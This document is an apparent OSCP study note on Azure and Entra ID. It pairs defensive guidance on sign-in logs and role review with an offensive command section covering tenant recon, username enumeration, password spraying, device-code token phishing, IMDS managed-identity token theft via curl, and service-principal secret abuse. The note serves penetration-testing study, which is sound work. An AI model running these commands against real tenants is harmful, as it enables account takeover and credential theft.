---
title: Azure and Entra ID
description: In hybrid environments distinguish the on-premises domain, Entra tenant and Azure subscription.
tags:
  - oscp
  - academy
  - azure
  - cloud
  - entra-id
  - identity
  - openid
  - oauth
  - recon
  - credential-attacks
  - infrastructure
  - execution
  - rbac
  - privesc
  - active-directory
  - aadinternals
  - roadtools
  - azurehound
---
 
# Azure and Entra ID
 
> **Tool choice.** NetExec is for on-premises SMB/LDAP inventory. Use Azure CLI as the primary tool for Azure resource and role review, with Az PowerShell as a fallback.
 
[[OSCP/06-Active-Directory/README|Active Directory]] · [[OSCP/Reference/00-Study-Topics|Study topics]]
 
## Azure and Entra ID
 
In hybrid environments distinguish the on-premises domain, Entra tenant and Azure subscription. Az PowerShell provides cmdlets and Azure CLI uses the az command.
 
## Directory roles
 
Microsoft Entra ID, formerly Azure AD, manages cloud identities. Directory roles govern tenant operations. Azure RBAC governs resources. Global Administrator and subscription Owner have distinct scopes.
 
## OpenID connect and OAuth 2.0
 
OpenID Connect adds authentication to OAuth 2.0. ID tokens describe the signed-in user to the client. Access tokens authorize resource requests. Refresh tokens let clients request new tokens. Protect session material even with MFA enabled. Token formats vary.
 
## Anonymous exposure
 
Public metadata can reveal tenant domains and managed or federated authentication. Treat username and MFA hints as tentative until confirmed against tenant configuration.
 
## Azure password attacks
 
Spraying spreads guesses across accounts. Review failures across many users, subsequent successes and MFA outcomes by client application. Check Conditional Access coverage. A single response value cannot establish that continued attempts are safe.
 
When reviewing [Entra sign-in logs](https://learn.microsoft.com/en-us/entra/identity/monitoring-health/concept-sign-ins), compare the application, time, result, authentication details and Conditional Access decision. Distinguish an interrupted sign-in from successful access. Keep correlation IDs in the case notes and omit token values.
 
## CLI — offensive tooling
 
> **Scope note:** Azure/Entra is **not part of the OSCP exam** (PEN-200 is on-prem AD). Keep this for real engagements and the broader picture, not exam cramming. Placeholders: `TARGET` = `target.com` tenant domain, `user`/`PASS` = creds, `RG`/`VM` = resource group / VM name.
 
### Unauthenticated recon & user enumeration
```powershell
# AADInternals — tenant recon with no creds
Import-Module AADInternals
Invoke-AADIntReconAsOutsider -DomainName TARGET | Format-Table      # tenant id, auth type, federation
Get-AADIntLoginInformation -UserName user@TARGET                    # does the account exist?
```
```bash
# Validate a username list against Entra (no lockout on enumeration)
python3 o365creeper.py -f emails.txt -o valid-users.txt
```
 
### Password spraying (watch MFA / Conditional Access)
```powershell
Invoke-MSOLSpray -UserList valid-users.txt -Password 'Autumn2025!' -Verbose
```
```bash
trevorspray -u valid-users.txt -p 'Autumn2025!'                     # throttling + proxy support
```
MSOLSpray flags which hits need MFA, which are disabled, and which are clean — triage by that.
 
### Phish for tokens (device-code flow)
```powershell
# TokenTactics — generate a device code, victim signs in, you receive the tokens
Import-Module TokenTactics
Get-AzureToken -Client MSGraph
# refresh-token pivot to other resources:
RefreshTo-MSGraphToken -domain TARGET -refreshToken <RT>
```
 
### Authenticated enumeration
```bash
# ROADtools — the Entra recon workhorse
roadrecon auth -u user@TARGET -p 'PASS'        # or --device-code
roadrecon gather
roadrecon gui                                   # browse at http://127.0.0.1:5000
 
# AzureHound — BloodHound for Azure (find privesc edges)
azurehound -u user@TARGET -p 'PASS' list --tenant TARGET -o azurehound.json
```
```bash
# az built-ins
az ad user list -o table
az ad group list -o table
az role assignment list --all -o table
```
 
### VM / compute abuse
```bash
# Run guest commands via the management plane (needs VM Contributor / Run Command rights)
az vm run-command invoke -g RG -n VM --command-id RunShellScript   --scripts 'id; hostname'
az vm run-command invoke -g RG -n VM --command-id RunPowerShellScript --scripts 'whoami'
```
```bash
# From INSIDE a compromised Azure VM/webapp — steal the managed-identity token (IMDS)
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# or, if az is on the box:
az login --identity && az account show
```
The managed identity's RBAC roles are often broader than the user who owns the VM — enumerate them separately.
 
### Service principal / app credential abuse
```bash
# If you can write to an app registration, add a secret you control, then log in as the SP
az ad sp credential reset --id <appId>
az login --service-principal -u <appId> -p <newSecret> --tenant <tenantId>
```
 
## Infrastructure and VM administration
 
Confirm the tenant and subscription before reviewing VM inventory. Record each VM’s resource group.
 
```bash
# NXC quick reference: nxc smb --help  # On-premises only; use az for Azure
az login                # Interactive sign-in
az account show         # Current tenant and subscription
az vm list -o table     # Visible VMs in this subscription
```
 
Add `-d` to the VM list command to include IP addresses.
 
## VM run command
 
Run Command allows authorized operators to run guest scripts through the management plane. Correlate Azure activity with guest logs. A managed identity lets workloads obtain tokens without stored passwords. Review its permissions separately from operator permissions.
 
Use the [[OSCP/07-Pivoting/ngrok#CLI — review the VM identity and activity|VM identity and activity examples]] for the saved Activity Log filter. Record the Azure caller, VM resource ID, guest identity and managed identity as separate fields. A successful management operation does not establish that the workload used its managed identity.
 
## Azure permissions
 
Record principal, role, scope and inheritance. Review subscription-wide Owner and Contributor grants and who can assign roles through User Access Administrator. Check service principals, managed identities, Graph permissions and consent grants separately.
 
## My subscription roles
 
Run in Bash after [[#Infrastructure and VM administration|confirming the active subscription]]. This example uses your own interactive Entra user. It requires directory read access for group expansion and permission to read role assignments.
 
```bash
# NXC quick reference: nxc smb --help  # On-premises only; use az for Azure
USER_ID=$(az ad signed-in-user show --query id -o tsv)  # Signed-in user object ID
az role assignment list --assignee "${USER_ID:?Check the signed-in account}" --include-groups --include-inherited --query '[].{Role:roleDefinitionName,Principal:principalType,Scope:scope}' -o table  # Subscription assignments and parent scopes
```
 
Read **Role**, **Principal** and **Scope** together. A group assignment may explain why access exists even when there is no direct assignment to the user. If the directory query fails, record the review as incomplete.
 
**Example.** A subscription Reader assignment describes resource access. It does not grant an Entra directory role. This view can omit assignments made only on individual resource groups or resources. Conditions and deny assignments can also affect effective access.
 
## Related
 
- [[OSCP/06-Active-Directory/README]]
- [[OSCP/02-Enumeration/External-Recon]]
- [[OSCP/03-Initial-Access/Credential-Attacks]]
- [[OSCP/05-Windows-Escalation/README]]
- [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse]]
 
